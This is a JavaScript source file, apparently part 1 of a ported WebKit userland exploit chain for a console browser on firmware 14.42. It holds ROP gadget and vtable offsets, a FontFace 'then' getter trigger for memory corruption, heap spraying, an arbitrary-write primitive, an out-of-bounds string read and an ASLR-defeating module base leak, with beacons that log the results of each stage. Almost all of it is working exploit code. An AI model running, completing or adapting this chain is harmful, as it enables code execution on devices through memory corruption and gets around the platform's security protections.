// Probe v14: 14.42 port of the galberik-userland-2.0 userland chain, part 1.
//
// Source: https://github.com/Andrew-dll/galberik-userland-2.0 (MIT), chain
// files heap.js / profiles.js, by Andriushka.exe (Andrew-dll). This is a
// derivative port: the chain logic is kept, probe beacons and failure
// diagnostics are added. Loaded before galberik-rop-v1.js and
// galberik-test-v1.js. Probe v14 runs this chain only; fontseg / got-scan /
// setctx / k1 are not loaded in v14.
//
// 14.42 anchors cross-checked against probe runs 5-43 (chain not run yet):
//   vtable_css_font_accessor 0x3198de8 = Stage-2 VT RVA (run 43 VT
//   0x816cd0de8 minus 0x3198de8 = WebKit base 0x813b38000, page aligned).
//   wk_errno_got 0x336a3c0 = VT + 0x1d15d8 = GOT + 0x15d8; run 5 dump:
//   GOT+0x15d8 = 0x827bfb890 = libkernel_web + 0xf890 (lk_errno),
//   GOT+0x15e0 = 0x827c07a50 = libkernel_web + 0x1ba50 (lk_getpid).
// The other WebKit gadget RVAs come from the galberik 14.40/14.42 profile.
// Nothing here is calibrated: every value is a candidate until the console
// log confirms the chain. 14.42 offsets stay calibrated:false.

//#region constants and profile
const GB_FIRMWARE = '14.42';
const GB_LAYOUT = {
  stringLen: 828,
  bucketSize: 104,
  bucketCount: 8,
  valueCharOffset: 68,
  bucketStride: 104,
  unicodeRangeMax: 0x10ffff,
  chars: 828,
  dataDelta: 20,
  triggerChar: 0x30,
  glyphValue: 2,
  objects: {
    sf: 0x004,
    font: 0x17c,
    glyphPage: 0x230,
    accessor: 0x278,
    ranges: 0x14c,
    table: 0x31c,
    hashTable: 0x1ac,
    r1: 0x134,
    r2: 0x13c,
    backend: 0x164,
    backendFn: 0x174,
  },
  notifySize: 0xc30,
  inlineRequestOffset: 0x2a4,
};

const GB_TUNING = {
  keysInGetter: 5,
  spray: 32,
  finalSpray: 64,
};

// galberik-userland-2.0 OFFSETS_14_40, used by its 14.42 profile. RVAs are
// relative to libSceNKWebKit (wk_*) or libkernel_web (lk_*).
const GB_OFFSETS_14_42 = {
  wk_ret: 0x2bc4,
  wk_pop_rax_ret: 0x2bc3,
  wk_pop_rdi_ret: 0x26d19,
  wk_pop_rsi_ret: 0xdaa,
  wk_pop_rdx_ret: 0x90362,
  wk_pop_rcx_ret: 0x49797,
  wk_store_rax_ret: 0x413da,
  wk_load_rax_rdi_ret: 0x5cc66,
  wk_pop_r14_ret: 0xda9,
  wk_leave_ret: 0xeeec,
  wk_ret_true: 0x4e9e0,
  wk_pivot: 0x2acc47e,
  wk_errno_got: 0x336a3c0,
  lk_errno: 0xf890,
  lk_getpid: 0x1ba50,
  lk_notify: 0x49a0,
  vtable_css_font_accessor: 0x3198de8,
  vtable_trivial_font_accessor: 0x3198e28,
  add_rax_rcx_ret: 0x56884,
  push_rax_ret: 0x38e43,
  jmp_rcx: 0x376b0,
};
//#endregion

//#region probe beacons and logging
const GB_RUN_ID = 'gb1442-' + Date.now().toString(36) + '-' + Math.floor(Math.random() * 0x7fffffff).toString(36);
let gb_beacon_seq = 0;
let gb_terminal = false;
let gb_verdict_ok = false;

// core.js logger calls beacon('LOG') and flush_beacons() when they exist.
function flush_beacons() {}

function beacon(tag, data) {
  let body = String(data);
  if (body.length > 1800) body = body.slice(0, 1800) + '...';
  try {
    const url =
      '/beacon/' + encodeURIComponent(tag) +
      '?rid=' + encodeURIComponent(GB_RUN_ID) +
      '&seq=' + (++gb_beacon_seq) +
      '&ts=' + Date.now();
    navigator.sendBeacon(url, body);
  } catch (ignore) {}
}

function gb_ui_line(text) {
  const el = document.getElementById('console');
  if (!el) return;
  if (typeof el.append === 'function') el.append(text + '\n');
  else el.textContent = (el.textContent || '') + text + '\n';
  el.scrollTop = el.scrollHeight;
}

function gb_log(tag, data) {
  beacon(tag, data);
  gb_ui_line('[' + tag + '] ' + String(data));
}

function gb_verdict(value, ok) {
  if (gb_terminal) return;
  gb_terminal = true;
  gb_verdict_ok = !!ok;
  beacon('VERDICT', value);
  gb_ui_line('[VERDICT] ' + value);
  const el = document.getElementById('verdict');
  if (el) {
    el.textContent = value;
    if (el.style) {
      el.style.background = ok ? '#d6f5cf' : '#f7d4d4';
      el.style.color = ok ? '#174a10' : '#5a1010';
    }
  }
}

// Synchronous XHR mark: it returns before the next native call, so the host
// keeps the mark if that call kills the WebProcess.
function gb_sync_mark(tag, data) {
  try {
    const x = new XMLHttpRequest();
    x.open('POST', '/beacon/' + encodeURIComponent(tag), false);
    x.setRequestHeader('Content-Type', 'text/plain');
    x.send(String(data));
  } catch (ignore) {}
}

function gb_err_text(e) {
  const name = e && e.name ? e.name : 'Error';
  const msg = e && e.message ? e.message : String(e);
  return name + ':' + String(msg).slice(0, 120);
}

function gb_data_text(data) {
  if (!data) return '';
  let out = '';
  try {
    out = typeof fields === 'function' ? fields(data) : '|' + JSON.stringify(data);
  } catch (ignore) {
    out = '';
  }
  if (out.length > 900) out = out.slice(0, 900) + '...';
  return out;
}

function gb_fail(message, data) {
  throw new ExploitError(message, data || null);
}
//#endregion

//#region byte helpers
function gb_hex32(v) {
  return '0x' + ('00000000' + (Number(v) >>> 0).toString(16)).slice(-8);
}

function gb_hex64(v) {
  let b;
  if (typeof v === 'bigint') b = BigInt.asUintN(64, v);
  else if (typeof v === 'number') b = BigInt.asUintN(64, BigInt(Math.trunc(v)));
  else b = BigInt.asUintN(64, BigInt(String(v)));
  return '0x' + b.toString(16).padStart(16, '0');
}

function gb_write_u8(buf, off, value) {
  buf[off] = value & 0xff;
}

function gb_write_u16(buf, off, value) {
  buf[off] = value & 0xff;
  buf[off + 1] = (value >>> 8) & 0xff;
}

function gb_write_u32(buf, off, value) {
  const v = value >>> 0;
  buf[off] = v & 0xff;
  buf[off + 1] = (v >>> 8) & 0xff;
  buf[off + 2] = (v >>> 16) & 0xff;
  buf[off + 3] = (v >>> 24) & 0xff;
}

function gb_write_u64(buf, off, value) {
  let x = BigInt.asUintN(64, typeof value === 'bigint' ? value : BigInt(value));
  for (let i = 0; i < 8; i += 1) {
    buf[off + i] = Number(x & 0xffn);
    x >>= 8n;
  }
}

function gb_read_u32(buf, off) {
  return (buf[off] | (buf[off + 1] << 8) | (buf[off + 2] << 16) | (buf[off + 3] << 24)) >>> 0;
}

function gb_read_u64(buf, off) {
  let x = 0n;
  for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(buf[off + i] & 0xff);
  return x;
}
//#endregion

//#region state and trigger
const gb_state = { leak: null, oob: null };
let gb_saved_then_descriptor = null;
let gb_then_getter_count = 0;
let gb_write_family_counter = 0;

function gb_drop_string_refs() {
  if (gb_state.leak) gb_state.leak.str = null;
  gb_state.oob = null;
}

function gb_then_getter_calls() {
  return gb_then_getter_count;
}

function gb_install_then_getter(handler) {
  gb_saved_then_descriptor = Object.getOwnPropertyDescriptor(FontFace.prototype, 'then') || null;
  let depth = 0;
  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get() {
      if (depth === 0) {
        depth = 1;
        gb_then_getter_count += 1;
        try {
          handler();
        } finally {
          depth = 0;
        }
      }
      return undefined;
    },
  });
}

function gb_restore_then_getter() {
  if (gb_saved_then_descriptor) Object.defineProperty(FontFace.prototype, 'then', gb_saved_then_descriptor);
  else delete FontFace.prototype.then;
  gb_saved_then_descriptor = null;
}

function gb_add_family(family, unicodeRange) {
  const desc = {};
  if (unicodeRange) desc.unicodeRange = unicodeRange;
  const face = new FontFace(family, 'local(Helvetica)', desc);
  face.loaded;
  document.fonts.add(face);
}

function gb_canvas_context() {
  const canvas = typeof OffscreenCanvas !== 'undefined'
    ? new OffscreenCanvas(10, 10)
    : Object.assign(document.createElement('canvas'), { width: 10, height: 10 });
  return canvas.getContext('2d');
}

function gb_measure(family, sizePx, text = 'a') {
  const ctx = gb_canvas_context();
  ctx.font = `${sizePx}px ${family}`;
  ctx.measureText(text);
}
//#endregion

//#region table helpers
function gb_bytes_to_flat_string(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i += 1) s += String.fromCharCode(bytes[i]);
  s.charCodeAt(bytes.length - 1);
  return s;
}

function gb_build_table_bytes(spec) {
  const LAYOUT = GB_LAYOUT;
  const a = new Uint8Array(LAYOUT.stringLen);
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * i;
    gb_write_u64(a, o, spec.buffer || 0n);
    gb_write_u32(a, o + 8, spec.cap || 0);
    gb_write_u32(a, o + 12, spec.size || 0);
  }
  return a;
}

function gb_bucket_state(str, bucketIndex) {
  const LAYOUT = GB_LAYOUT;
  const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * bucketIndex;
  const b = [];
  for (let k = 0; k < 16; k += 1) b.push(str.charCodeAt(o + k) & 0xff);
  const inline = [];
  for (let k = 0; k < 16; k += 1) inline.push(str.charCodeAt(o + 16 + k) & 0xff);
  const buf = gb_read_u64(b, 0);
  const cap = gb_read_u32(b, 8);
  const size = gb_read_u32(b, 12);
  return {
    buffer: buf,
    cap,
    size,
    inlineFrom: gb_read_u32(inline, 0),
    inlineTo: gb_read_u32(inline, 4),
    inlinePtr: gb_read_u64(inline, 8),
  };
}

function gb_detect_leak(str) {
  const LAYOUT = GB_LAYOUT;
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const st = gb_bucket_state(str, i);
    const validTo = st.inlineTo === 0x7fffffff || st.inlineTo === LAYOUT.unicodeRangeMax;
    if (st.size === 1 && st.cap === 1 && st.buffer !== 0n && validTo) {
      const chunk = st.buffer - BigInt(LAYOUT.bucketSize) - BigInt(LAYOUT.bucketSize * i);
      return { chunk };
    }
  }
  return null;
}
//#endregion

//#region leak round
function gb_run_leak_round(config) {
  const LAYOUT = GB_LAYOUT;
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  const family = 'galberik_2_0_fake_font_leak';
  const bytes = gb_build_table_bytes({ buffer: 0n, cap: 0, size: 0 });
  const spray = [];
  gb_add_family(family, null);
  let triggered = false;

  gb_install_then_getter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        gb_measure(family + ', sans-serif', 30 + k);
      } catch (ignore) {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(gb_bytes_to_flat_string(bytes));
      } catch (ignore) {}
    }
  });

  gb_sync_mark('GB-SYNC-LEAK', 'stage=leak|keys=' + nKeys + '|spray=' + sprayN);
  let triggerErr = '';
  try {
    gb_measure(family, 10);
  } catch (e) {
    triggerErr = gb_err_text(e);
  } finally {
    gb_restore_then_getter();
  }

  let hit = null;
  let hitIndex = -1;
  for (let i = 0; i < spray.length; i += 1) {
    const d = gb_detect_leak(spray[i]);
    if (d) {
      hit = d;
      hitIndex = i;
      break;
    }
  }
  let diag = null;
  if (!hit) {
    const samples = [];
    let changed = 0;
    for (let i = 0; i < spray.length; i += 1) {
      const s = spray[i];
      const diffs = [];
      for (let j = 0; j < LAYOUT.stringLen; j += 1) {
        const c = s.charCodeAt(j) & 0xff;
        if (c !== bytes[j]) {
          if (diffs.length < 12) diffs.push([j, c, bytes[j]]);
          else diffs.push([j]);
        }
      }
      if (diffs.length) {
        changed += 1;
        if (samples.length < 3) {
          const states = [];
          for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
            const st = gb_bucket_state(s, b);
            states.push([st.size, st.cap, gb_hex64(st.buffer), st.inlineFrom, st.inlineTo, gb_hex64(st.inlinePtr)]);
          }
          samples.push({ i, len: s.length, diffs: diffs.slice(0, 12), diffCount: diffs.length, states });
        }
      }
    }
    diag = { getterCalls: gb_then_getter_calls(), nKeys, sprayLen: spray.length, changed, samples, triggered, triggerErr };
  }
  gb_log(
    'MEASURE-GB-LEAK',
    'ok=' + (hit ? 1 : 0) +
      '|hitIdx=' + hitIndex +
      '|chunk=' + (hit ? gb_hex64(hit.chunk) : 'none') +
      '|getterCalls=' + gb_then_getter_calls() +
      '|sprayLen=' + spray.length +
      '|changed=' + (diag ? diag.changed : 0) +
      '|triggered=' + (triggered ? 1 : 0) +
      '|triggerErr=' + triggerErr,
  );
  if (!hit && diag && diag.samples.length) {
    const s = diag.samples[0];
    const states = s.states
      .map((x, idx) => 'b' + idx + '=' + x[0] + ',' + x[1] + ',' + x[2] + ',' + x[3] + ',' + x[4] + ',' + x[5])
      .join(';');
    gb_log(
      'MEASURE-GB-LEAK-DIAG',
      'i=' + s.i + '|len=' + s.len + '|diffs=' + s.diffCount + '|first=' + JSON.stringify(s.diffs.slice(0, 4)) + '|states=' + states,
    );
  }
  return { ok: !!hit, spray, hit, hitIndex, diag, triggerErr };
}

function gb_stage_leak(config) {
  const r = gb_run_leak_round(config);
  if (!r.ok) gb_fail('GB_LEAK_FAIL', r.diag);
  config.chunk = r.hit.chunk;
  gb_state.leak = {
    chunk: r.hit.chunk,
    str: r.spray[r.hitIndex],
  };
}
//#endregion

//#region write round
function gb_run_write_round(target, from, to, config) {
  const LAYOUT = GB_LAYOUT;
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  const label = config.gbWriteLabel || 'w';
  if (!(from >= 0 && to >= from && to <= LAYOUT.unicodeRangeMax)) gb_fail('GB_WRITE_RANGE', { from, to });
  const range = `U+${from.toString(16).toUpperCase()}-${to.toString(16).toUpperCase()}`;
  const family = `galberik_2_0_fake_font_write_${(gb_write_family_counter += 1)}`;
  const targetBig = BigInt(target);
  const bytes = gb_build_table_bytes({ buffer: targetBig, cap: 1, size: 0 });
  const spray = [];
  gb_add_family(family, range);
  let triggered = false;

  gb_install_then_getter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        gb_measure(family + ', sans-serif', 30 + k);
      } catch (ignore) {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(gb_bytes_to_flat_string(bytes));
      } catch (ignore) {}
    }
  });

  gb_sync_mark('GB-SYNC-WRITE', 'label=' + label + '|target=' + gb_hex64(targetBig) + '|keys=' + nKeys + '|spray=' + sprayN);
  let triggerErr = '';
  try {
    gb_measure(family, 10);
  } catch (e) {
    triggerErr = gb_err_text(e);
  } finally {
    gb_restore_then_getter();
  }

  let reclaimed = false;
  const diagChanged = [];
  for (let i = 0; i < spray.length; i += 1) {
    for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
      const st = gb_bucket_state(spray[i], b);
      if (st.size === 1 && st.cap === 1 && st.buffer === targetBig) {
        reclaimed = true;
        break;
      }
      if (st.size !== 0 || st.cap !== 1 || st.buffer !== targetBig) {
        diagChanged.push([i, b, st.size, st.cap, gb_hex64(st.buffer)]);
      }
    }
    if (reclaimed) break;
  }
  let diag = null;
  if (!reclaimed) {
    diag = {
      getterCalls: gb_then_getter_calls(),
      nKeys,
      sprayLen: spray.length,
      changed: diagChanged.length,
      samples: diagChanged.slice(0, 12),
      triggered,
      triggerErr,
    };
  }
  gb_log(
    'MEASURE-GB-WRITE',
    'label=' + label +
      '|ok=' + (reclaimed ? 1 : 0) +
      '|target=' + gb_hex64(targetBig) +
      '|from=' + gb_hex32(from) +
      '|to=' + gb_hex32(to) +
      '|getterCalls=' + gb_then_getter_calls() +
      '|sprayLen=' + spray.length +
      '|triggered=' + (triggered ? 1 : 0) +
      '|triggerErr=' + triggerErr +
      (diag ? '|changed=' + diag.changed : ''),
  );
  if (!reclaimed && diagChanged.length) {
    gb_log(
      'MEASURE-GB-WRITE-DIAG',
      'label=' + label + '|' +
        diagChanged
          .slice(0, 8)
          .map((x) => 'i' + x[0] + 'b' + x[1] + '=' + x[2] + ',' + x[3] + ',' + x[4])
          .join(';'),
    );
  }
  return { ok: reclaimed, diag, triggerErr };
}

function gb_stage_write16(target, from, to, config, label) {
  config.gbWriteLabel = label || 'w';
  const r = gb_run_write_round(target, from, to, config);
  if (!r.ok) gb_fail('GB_WRITE_FAIL', r.diag);
  config.gbWriteLabel = '';
}
//#endregion

//#region OOB and module base
function gb_stage_oob(config) {
  const LAYOUT = GB_LAYOUT;
  if (!gb_state.leak) gb_fail('GB_OOB_NO_LEAK');
  const chars = gb_state.leak.chunk + BigInt(LAYOUT.dataDelta);
  gb_log('MEASURE-GB-OOB-START', 'chunk=' + gb_hex64(gb_state.leak.chunk) + '|chars=' + gb_hex64(chars) + '|len=' + gb_state.leak.str.length);
  gb_stage_write16(chars, 2, LAYOUT.unicodeRangeMax, config, 'oob1');
  const str = gb_state.leak.str;
  let ptr = 0n;
  for (let i = 7; i >= 0; i -= 1) ptr = (ptr << 8n) | BigInt(str.charCodeAt(8 + i) & 0xff);
  gb_log('MEASURE-GB-OOB-PTR', 'ptr=' + gb_hex64(ptr) + '|len=' + str.length);
  if (ptr === 0n && str.length >= 16) {
    gb_fail('GB_OOB_BASE', { ptr: '0', len: str.length });
  }
  gb_stage_write16(gb_state.leak.chunk, 2, LAYOUT.unicodeRangeMax, config, 'oob2');
  const base = ptr === 0n ? null : ptr;
  gb_state.oob = { str: gb_state.leak.str, base };
  config.oobBase = base;
  gb_log('MEASURE-GB-OOB-READY', 'base=' + (base === null ? 'null' : gb_hex64(base)) + '|len=' + gb_state.leak.str.length);
}

function gb_oob_byte(off) {
  if (!gb_state.oob) gb_fail('GB_OOB_STATE');
  return gb_state.oob.str.charCodeAt(off) & 0xff;
}

function gb_oob_u64(off) {
  let x = 0n;
  for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(gb_oob_byte(off + i));
  return x;
}

function gb_leak_module_base(config) {
  const OFFSETS = GB_OFFSETS_14_42;
  if (!gb_state.oob) gb_fail('GB_BASE_NO_OOB');
  const v = gb_oob_u64(0);
  const vtable = BigInt(OFFSETS.vtable_css_font_accessor);
  const lowOk = (v & 0xfffn) === (vtable & 0xfffn);
  const base = v - vtable;
  const alignOk = (base & 0xfffn) === 0n;
  gb_log(
    'MEASURE-GB-BASE',
    'oob0=' + gb_hex64(v) +
      '|wantLow=0x' + Number(vtable & 0xfffn).toString(16) +
      '|lowOk=' + (lowOk ? 1 : 0) +
      '|base=' + gb_hex64(base) +
      '|alignOk=' + (alignOk ? 1 : 0),
  );
  if (!lowOk) gb_fail('GB_VTABLE_SHAPE', { value: gb_hex64(v) });
  if (!alignOk) gb_fail('GB_BASE_ALIGN', { base: gb_hex64(base) });
  config.moduleBase = base;
}
//#endregion
